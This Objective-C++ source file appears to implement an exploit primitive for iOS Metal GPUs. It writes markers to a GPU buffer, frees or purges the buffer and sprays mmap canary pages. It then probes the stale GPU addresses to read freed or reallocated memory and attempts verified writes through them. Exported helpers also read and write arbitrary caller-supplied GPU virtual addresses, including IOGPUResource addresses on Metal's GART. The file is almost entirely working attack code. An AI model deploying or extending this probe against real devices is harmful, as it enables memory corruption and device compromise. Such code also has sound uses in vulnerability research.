// stale_tlb_oracle.mm
// Pure Objective-C++ (ARC), Metal 4, arm64e iOS 26.0+.
// Build (cross-compile from macOS):
//   xcrun clang++ -x objective-c++ -std=c++17 -fobjc-arc -O2 -Wall \
//     -arch arm64e -miphoneos-version-min=26.0 -isysroot $(xcrun --sdk iphoneos --show-sdk-path) \
//     -c stale_tlb_oracle.mm -o stale_tlb_oracle.o

#import "stale_tlb_oracle.h"
#import <Metal/Metal.h>
#import <Foundation/Foundation.h>
#include <dispatch/dispatch.h>
#include <sys/mman.h>
#include <unistd.h>
#include <vector>
#include <cstring>

static NSString* const kSTOShader = @R"MSL(
#include <metal_stdlib>
using namespace metal;

kernel void sto_store(const device uint64_t* addrs [[buffer(0)]],
                      constant uint32_t& baseValue [[buffer(1)]],
                      constant uint32_t& count [[buffer(2)]],
                      uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    device atomic_uint* p = (device atomic_uint*)(uintptr_t)addrs[tid];
    atomic_exchange_explicit(p, baseValue + tid, memory_order_relaxed);
}

kernel void sto_read(const device uint64_t* addrs [[buffer(0)]],
                     constant uint32_t& count [[buffer(2)]],
                     device uint32_t* outVals [[buffer(3)]],
                     uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    device atomic_uint* p = (device atomic_uint*)(uintptr_t)addrs[tid];
    outVals[tid] = atomic_fetch_add_explicit(p, (uint)0, memory_order_relaxed);
}

kernel void sto_rw(const device uint64_t* addrs [[buffer(0)]],
                   constant uint32_t& baseValue [[buffer(1)]],
                   constant uint32_t& count [[buffer(2)]],
                   device uint32_t* outVals [[buffer(3)]],
                   uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    device atomic_uint* p = (device atomic_uint*)(uintptr_t)addrs[tid];
    atomic_exchange_explicit(p, baseValue + tid, memory_order_relaxed);
    outVals[tid] = atomic_fetch_add_explicit(p, (uint)0, memory_order_relaxed);
}
)MSL";

static uint32_t gSTOWarmCounter = 0x11000000u;

@interface STOContext : NSObject
@property(nonatomic, strong) id<MTLDevice> dev;
@property(nonatomic, strong) id<MTLComputePipelineState> pStore;
@property(nonatomic, strong) id<MTLComputePipelineState> pRead;
@property(nonatomic, strong) id<MTLComputePipelineState> pRW;
@property(nonatomic, strong) id<MTLBuffer> ab;
@property(nonatomic, strong) id<MTLBuffer> outB;
@property(nonatomic, strong) id<MTLBuffer> dummy;
@property(nonatomic, strong) id<MTLResidencySet> rsDummy;
@property(nonatomic, strong) id<MTLCommandQueue> fallbackQueue;
@end
@implementation STOContext
@end

static STOContext* GetCtx(void) {
    static STOContext* ctx = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        ctx = [STOContext new];
        ctx.dev = MTLCreateSystemDefaultDevice();
        NSError* err = nil;
        id<MTLLibrary> lib = [ctx.dev newLibraryWithSource:kSTOShader options:nil error:&err];
        if (!lib) { NSLog(@"STO MSL compile error: %@", err); ctx = nil; return; }
        ctx.pStore = [ctx.dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"sto_store"] error:&err];
        ctx.pRead  = [ctx.dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"sto_read"] error:&err];
        ctx.pRW    = [ctx.dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"sto_rw"] error:&err];
        ctx.ab     = [ctx.dev newBufferWithLength:4096*8 options:MTLResourceStorageModeShared];
        ctx.outB   = [ctx.dev newBufferWithLength:4096*4 options:MTLResourceStorageModeShared];
        ctx.dummy  = [ctx.dev newBufferWithLength:16384 options:MTLResourceStorageModeShared];
        MTLResidencySetDescriptor* rd = [MTLResidencySetDescriptor new]; rd.initialCapacity = 1;
        ctx.rsDummy = [ctx.dev newResidencySetWithDescriptor:rd error:nil];
        [ctx.rsDummy addAllocation:ctx.dummy];
        [ctx.rsDummy commit];
        ctx.fallbackQueue = [ctx.dev newCommandQueue];
    });
    return ctx;
}

static STOContext* GetCtx(void);

static NSMutableDictionary* gDevCtxMap = nil;
static STOContext* CtxForDevice(id<MTLDevice> dev) {
    if (!dev) return GetCtx();
    id defDev = MTLCreateSystemDefaultDevice();
    if (dev == defDev) return GetCtx();
    if (!gDevCtxMap) gDevCtxMap = [NSMutableDictionary new];
    @synchronized(gDevCtxMap) {
        NSValue *key = [NSValue valueWithPointer:(__bridge const void*)(dev)];
        STOContext *c = gDevCtxMap[key];
        if (c) return c;
        c = [STOContext new];
        c.dev = dev;
        NSError* err = nil;
        id<MTLLibrary> lib = [dev newLibraryWithSource:kSTOShader options:nil error:&err];
        if (!lib) return GetCtx();
        c.pStore = [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"sto_store"] error:&err];
        c.pRead  = [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"sto_read"] error:&err];
        c.pRW    = [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"sto_rw"] error:&err];
        c.ab     = [dev newBufferWithLength:4096*8 options:MTLResourceStorageModeShared];
        c.outB   = [dev newBufferWithLength:4096*4 options:MTLResourceStorageModeShared];
        c.dummy  = [dev newBufferWithLength:16384 options:MTLResourceStorageModeShared];
        MTLResidencySetDescriptor* rd = [MTLResidencySetDescriptor new]; rd.initialCapacity = 1;
        c.rsDummy = [dev newResidencySetWithDescriptor:rd error:nil];
        [c.rsDummy addAllocation:c.dummy];
        [c.rsDummy commit];
        c.fallbackQueue = [dev newCommandQueue];
        gDevCtxMap[key] = c;
        return c;
    }
}
static NSMutableArray* gKnownQueues = nil;
static NSMutableArray* gKnownDevs = nil;
extern "C" void STO_RegisterQueueDevice(void *qPtr, void *devPtr) {

    if (!qPtr || !devPtr) return;
    if (!gKnownQueues) { gKnownQueues = [NSMutableArray new]; gKnownDevs = [NSMutableArray new]; }
    [gKnownQueues addObject:[NSValue valueWithPointer:qPtr]];
    [gKnownDevs addObject:(__bridge id)devPtr];
}
static id<MTLDevice> DeviceForQueue(id<MTLCommandQueue> q) {
    if (!q) return MTLCreateSystemDefaultDevice();
    if ([q respondsToSelector:@selector(device)]) return [q device];
    if (gKnownQueues) {
        NSValue *k = [NSValue valueWithPointer:(__bridge const void*)q];
        for (NSUInteger i = 0; i < gKnownQueues.count; i++) {
            if ([gKnownQueues[i] isEqual:k]) return gKnownDevs[i];
        }
    }
    return MTLCreateSystemDefaultDevice();
}

@interface STOToken : NSObject {
@public
    STO_Config cfg;
    uint32_t warmBase;
    uint64_t victimVA;
    uint32_t pages;
    id<MTLBuffer> victim;
    id<MTLCommandQueue> probeQueue;
    std::vector<void*> mmaps;
}
@end
@implementation STOToken
- (void)dealloc {
    for (void* p : mmaps) if (p && p != MAP_FAILED) munmap(p, cfg.victimBytes);
}
@end

// Commit CB with timeout; returns cb.status or 0 if timed out, sets *completedOk
static void CommitWithTimeout(id<MTLCommandBuffer> cb, uint32_t timeoutMs, int *completedOk) {
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [cb addCompletedHandler:^(id<MTLCommandBuffer> b) {
        (void)b;
        dispatch_semaphore_signal(sem);
    }];
    [cb commit];
    long r = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)timeoutMs * NSEC_PER_MSEC));
    if (r != 0) {
        *completedOk = 0;
    } else {
        *completedOk = (cb.status == MTLCommandBufferStatusCompleted) ? 1 : 0;
    }
}

static int RunStore(STOContext* ctx, id<MTLCommandQueue> q, const std::vector<uint64_t>& vas, uint32_t base, id<MTLBuffer> declaredBuf, uint32_t timeoutMs) {
    uint32_t n = (uint32_t)vas.size();
    memcpy(ctx.ab.contents, vas.data(), n*8);
    id<MTLCommandBuffer> cb = [q commandBuffer];
    id<MTLComputeCommandEncoder> e = [cb computeCommandEncoder];
    [e setComputePipelineState:ctx.pStore];
    [e setBuffer:ctx.ab offset:0 atIndex:0];
    [e setBytes:&base length:4 atIndex:1];
    [e setBytes:&n length:4 atIndex:2];
    if (declaredBuf) [e useResource:declaredBuf usage:MTLResourceUsageWrite];
    [e dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(n > 64 ? 64 : n,1,1)];
    [e endEncoding];
    if (!declaredBuf) [cb useResidencySet:ctx.rsDummy];
    int ok = 0;
    CommitWithTimeout(cb, timeoutMs, &ok);
    return ok;
}

static int RunReadOrRW(STOContext* ctx, id<MTLCommandQueue> q, const std::vector<uint64_t>& vas, BOOL isWrite, uint32_t base, uint32_t* outVals, uint32_t timeoutMs, uint64_t* rawStatus) {
    uint32_t n = (uint32_t)vas.size();
    if (!n) return 1;
    memcpy(ctx.ab.contents, vas.data(), n*8);
    memset(ctx.outB.contents, 0xFF, n*4);
    id<MTLCommandBuffer> cb = [q commandBuffer];
    id<MTLComputeCommandEncoder> e = [cb computeCommandEncoder];
    [e setComputePipelineState:isWrite ? ctx.pRW : ctx.pRead];
    [e setBuffer:ctx.ab offset:0 atIndex:0];
    if (isWrite) [e setBytes:&base length:4 atIndex:1];
    [e setBytes:&n length:4 atIndex:2];
    [e setBuffer:ctx.outB offset:0 atIndex:3];
    [e dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(n > 64 ? 64 : n,1,1)];
    [e endEncoding];
    [cb useResidencySet:ctx.rsDummy];
    int ok = 0;
    CommitWithTimeout(cb, timeoutMs, &ok);
    if (rawStatus) *rawStatus = (uint64_t)cb.status;
    if (ok) memcpy(outVals, ctx.outB.contents, n*4);
    return ok;
}

STO_Config STO_DefaultConfig(void) {
    STO_Config c;
    memset(&c, 0, sizeof(c));
    c.victimBytes = 65536;
    c.probeTimeoutMs = 250;
    c.useQueueVA = 1;
    c.enableGuardedWrite = 1;
    c.mmapReclaimCount = 0;
    return c;
}

void* STO_BeginTrial(const STO_Config *cfgIn, void *targetQueue, uint64_t *outVictimVA) {
    @autoreleasepool {
        id<MTLCommandQueue> tq = targetQueue ? (__bridge id<MTLCommandQueue>)targetQueue : nil;
        STOContext* ctx = CtxForDevice(DeviceForQueue(tq));
        if (!ctx) return NULL;
        STO_Config cfg = cfgIn ? *cfgIn : STO_DefaultConfig();
        if (cfg.victimBytes < 16384 || (cfg.victimBytes % 16384) != 0 || cfg.victimBytes > 16*1024*1024) return NULL;
        if (cfg.probeTimeoutMs == 0) cfg.probeTimeoutMs = 250;
        uint32_t pages = cfg.victimBytes / 16384;
        if (pages > 4096) return NULL;

        STOToken* tok = [STOToken new];
        tok->cfg = cfg;
        tok->pages = pages;
        tok->victimVA = 0;
        tok->warmBase = __sync_fetch_and_add(&gSTOWarmCounter, 0x10000u) + 0x10000000u;
        tok->probeQueue = (cfg.useQueueVA && tq) ? tq : ctx.fallbackQueue;

        @autoreleasepool {
            id<MTLBuffer> v = [ctx.dev newBufferWithLength:cfg.victimBytes options:MTLResourceStorageModeShared];
            if (!v) return NULL;
            tok->victim = v;
            tok->victimVA = v.gpuAddress;
            if (outVictimVA) *outVictimVA = v.gpuAddress;
        }

        std::vector<uint64_t> vas(pages);
        for (uint32_t i = 0; i < pages; ++i) vas[i] = tok->victimVA + (uint64_t)i*16384;
        BOOL warmOK = NO;
        if (RunStore(ctx, tok->probeQueue, vas, tok->warmBase, tok->victim, cfg.probeTimeoutMs)) {
            volatile uint32_t* cp = (volatile uint32_t*)tok->victim.contents;
            warmOK = YES;
            for (uint32_t i = 0; i < pages; ++i) if (cp[i*4096] != tok->warmBase + i) { warmOK = NO; break; }
        }
        if (!warmOK) {
            // Try on fallback queue once in case custom queue stalled
            if (!RunStore(ctx, ctx.fallbackQueue, vas, tok->warmBase, tok->victim, cfg.probeTimeoutMs)) {
                return NULL;
            }
            volatile uint32_t* cp = (volatile uint32_t*)tok->victim.contents;
            for (uint32_t i = 0; i < pages; ++i) if (cp[i*4096] != tok->warmBase + i) return NULL;
        }
        // Note: caller retains returned CF pointer bridged (caller must call STO_EndTrial to release)
        return (void*)CFBridgingRetain(tok);
    }
}

void STO_ReleaseVictim(void *token, uint32_t purgeMode) {
    STOToken* tok = (__bridge STOToken*)token;
    if (!tok || !tok->victim) return;
    @autoreleasepool {
        __weak id<MTLBuffer> wb = tok->victim;
        if (purgeMode == 1) [tok->victim setPurgeableState:MTLPurgeableStateVolatile];
        else if (purgeMode == 2) [tok->victim setPurgeableState:MTLPurgeableStateEmpty];
        tok->victim = nil;
        // Drain autoreleasepool and give Metal's deferred release queue a chance to drop it,
        // then caller can still choose to unmap via its own GART handle if needed.
        for (int i = 0; i < 50 && wb != nil; ++i) usleep(1000);
    }
}

STO_ProbeResult STO_ProbeAfterUnmap(void *token) {
    STO_ProbeResult r;
    memset(&r, 0, sizeof(r));
    STOToken* tok = (__bridge STOToken*)token;
    if (!tok) return r;
    STOContext* ctx = CtxForDevice(DeviceForQueue(tok->probeQueue));
    if (!ctx) return r;

    std::vector<uint64_t> vas(tok->pages);
    for (uint32_t i = 0; i < tok->pages; ++i) vas[i] = tok->victimVA + (uint64_t)i*16384;
    std::vector<uint32_t> vals(tok->pages, 0), guardIdx;

    // Spawn mmap reclaim AFTER unmap if configured and not yet spawned
    if (tok->cfg.mmapReclaimCount > 0 && tok->mmaps.empty()) {
        tok->mmaps.resize(tok->cfg.mmapReclaimCount, MAP_FAILED);
        uint32_t pages = tok->pages;
        for (uint32_t j = 0; j < tok->cfg.mmapReclaimCount; ++j) {
            void* mp = mmap(NULL, tok->cfg.victimBytes, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
            tok->mmaps[j] = mp;
            if (mp != MAP_FAILED) {
                volatile uint32_t* p = (volatile uint32_t*)mp;
                for (uint32_t i = 0; i < pages; ++i) {
                    p[i*4096] = 0x50000000u | ((j & 0xFFu) << 16) | (i & 0xFFFFu);
                }
            }
        }
    }

    uint64_t rawStatus = 0;
    if (!RunReadOrRW(ctx, tok->probeQueue, vas, NO, 0, vals.data(), tok->cfg.probeTimeoutMs, &rawStatus)) {
        r.completed = 0;
        r.cbStatus = rawStatus;
        r.totalPages = tok->pages;
        return r;
    }
    r.completed = 1;
    r.cbStatus = rawStatus;
    r.totalPages = tok->pages;

    for (uint32_t i = 0; i < tok->pages; ++i) {
        uint32_t v = vals[i];
        if (v == tok->warmBase + i) {
            r.readWarmPages++;
            guardIdx.push_back(i);
        } else if (v == 0) {
            r.readZeroPages++;
        } else if ((v & 0xFF000000u) == 0x50000000u) {
            uint32_t j = (v >> 16) & 0xFFu;
            uint32_t idx = v & 0xFFFFu;
            if (j < tok->mmaps.size() && idx < tok->pages && tok->mmaps[j] && tok->mmaps[j] != MAP_FAILED) {
                volatile uint32_t* mp = (volatile uint32_t*)tok->mmaps[j];
                if (mp[idx*4096] == v) {
                    r.readMmapCanaryPages++;
                    guardIdx.push_back(i | 0x80000000u);
                } else r.readOtherPages++;
            } else r.readOtherPages++;
        } else {
            r.readOtherPages++;
        }
    }

    if (tok->cfg.enableGuardedWrite && !guardIdx.empty()) {
        std::vector<uint64_t> qvas;
        std::vector<uint32_t> qslot;
        for (uint32_t slot : guardIdx) {
            uint32_t i = slot & 0x7FFFFFFFu;
            // Re-read immediately before guarded write to make sure page still matches expected token
            std::vector<uint64_t> one(1, vas[i]);
            uint32_t rb = 0;
            if (RunReadOrRW(ctx, tok->probeQueue, one, NO, 0, &rb, tok->cfg.probeTimeoutMs, NULL)) {
                BOOL stillOurs = ((slot & 0x80000000u) == 0 && rb == tok->warmBase + i);
                if (slot & 0x80000000u) {
                    uint32_t j = (vals[i] >> 16) & 0xFFu, pi = vals[i] & 0xFFFFu;
                    volatile uint32_t* mp = (volatile uint32_t*)tok->mmaps[j];
                    stillOurs = (mp && rb == mp[pi*4096]);
                }
                if (stillOurs) { qvas.push_back(vas[i]); qslot.push_back(i); }
            }
        }
        if (!qvas.empty()) {
            uint32_t magicBase = 0x7B000000u;
            std::vector<uint32_t> wout(qvas.size(), 0);
            if (RunReadOrRW(ctx, tok->probeQueue, qvas, YES, magicBase, wout.data(), tok->cfg.probeTimeoutMs, NULL)) {
                r.guardWriteAttempted = (uint32_t)qvas.size();
                // Read back after write to verify persistence at old VA
                std::vector<uint32_t> chk(qvas.size(), 0);
                if (RunReadOrRW(ctx, tok->probeQueue, qvas, NO, 0, chk.data(), tok->cfg.probeTimeoutMs, NULL)) {
                    for (size_t k = 0; k < qvas.size(); ++k) if (chk[k] == magicBase + k) r.guardWriteVerified++;
                }
            }
        }
    }

    r.staleSuspected = (r.readWarmPages > 0 || r.guardWriteVerified > 0) ? 1 : 0;
    r.crossPageSuspected = (r.readMmapCanaryPages > 0) ? 1 : 0;
    return r;
}

void STO_EndTrial(void *token) {
    if (!token) return;
    STOToken* tok = (STOToken*)CFBridgingRelease(token);
    tok->victim = nil;
}

// Probe arbitrary external VA (e.g. IOGPUResource VA on Metal's GART).
// expectedWarmBase: values written at page starts were expectedWarmBase + i (pass 0 to disable warm match -> all non-zero counted as readOtherPages, warm=0).
// queue: optional MTLCommandQueue* (bridged void*); NULL uses internal fallback queue.
extern "C" int STO_ReadExternalRaw(const uint64_t *vas, uint32_t count, uint32_t *outVals, void *queue, uint32_t timeoutMs) {
    if (!vas || !count || !outVals || count > 4096) return 0;
    @autoreleasepool {
        id<MTLCommandQueue> q = queue ? (__bridge id<MTLCommandQueue>)queue : nil;
        STOContext* ctx = CtxForDevice(DeviceForQueue(q));
        if (!ctx) return 0;
        if (!q) q = ctx.fallbackQueue;
        std::vector<uint64_t> vlist(vas, vas + count);
        uint64_t rawSt = 0;
        int ok = RunReadOrRW(ctx, q, vlist, NO, 0, outVals, timeoutMs, &rawSt);
        return ok;
    }
}

STO_ProbeResult STO_ProbeExternalVA(const uint64_t *vas, uint32_t count, uint32_t expectedWarmBase, void *queue, uint32_t timeoutMs, uint32_t guardedWrite) {
    STO_ProbeResult r;
    memset(&r, 0, sizeof(r));
    if (!vas || !count || count > 4096) return r;
    @autoreleasepool {
        id<MTLCommandQueue> q = queue ? (__bridge id<MTLCommandQueue>)queue : nil;
        STOContext* ctx = CtxForDevice(DeviceForQueue(q));
        if (!ctx) return r;
        if (!q) q = ctx.fallbackQueue;
        if (!timeoutMs) timeoutMs = 250;
        std::vector<uint64_t> vlist(vas, vas + count);
        std::vector<uint32_t> vals(count, 0);
        uint64_t rawSt = 0;
        if (!RunReadOrRW(ctx, q, vlist, NO, 0, vals.data(), timeoutMs, &rawSt)) {
            r.completed = 0; r.cbStatus = rawSt; return r;
        }
        r.completed = 1; r.cbStatus = rawSt; r.totalPages = count;
        std::vector<uint32_t> guardIdx;
        for (uint32_t i = 0; i < count; i++) {
            uint32_t v = vals[i];
            if (expectedWarmBase && v == expectedWarmBase + i) { r.readWarmPages++; guardIdx.push_back(i); }
            else if (v == 0) r.readZeroPages++;
            else if ((v & 0xFF000000u) == 0x50000000u || (v & 0xFFFF0000u) == 0x66660000u) { r.readMmapCanaryPages++; guardIdx.push_back(i | 0x80000000u); }
            else r.readOtherPages++;
        }
        if (guardedWrite && !guardIdx.empty()) {
            std::vector<uint64_t> qvas;
            for (uint32_t slot : guardIdx) {
                uint32_t i = slot & 0x7FFFFFFFu;
                uint32_t rb = 0;
                if (RunReadOrRW(ctx, q, std::vector<uint64_t>(1, vlist[i]), NO, 0, &rb, timeoutMs, NULL)) {
                    BOOL ok = ((slot & 0x80000000u) == 0) ? (rb == expectedWarmBase + i) : (rb == vals[i]);
                    if (ok) qvas.push_back(vlist[i]);
                }
            }
            if (!qvas.empty()) {
                uint32_t magicBase = 0x7B000000u;
                std::vector<uint32_t> wout(qvas.size(), 0), chk(qvas.size(), 0);
                if (RunReadOrRW(ctx, q, qvas, YES, magicBase, wout.data(), timeoutMs, NULL)) {
                    r.guardWriteAttempted = (uint32_t)qvas.size();
                    if (RunReadOrRW(ctx, q, qvas, NO, 0, chk.data(), timeoutMs, NULL)) {
                        for (size_t k = 0; k < qvas.size(); ++k) if (chk[k] == magicBase + k) r.guardWriteVerified++;
                    }
                }
            }
        }
        r.staleSuspected = (r.readWarmPages > 0 || r.guardWriteVerified > 0) ? 1 : 0;
        r.crossPageSuspected = (r.readMmapCanaryPages > 0) ? 1 : 0;
    }
    return r;
}
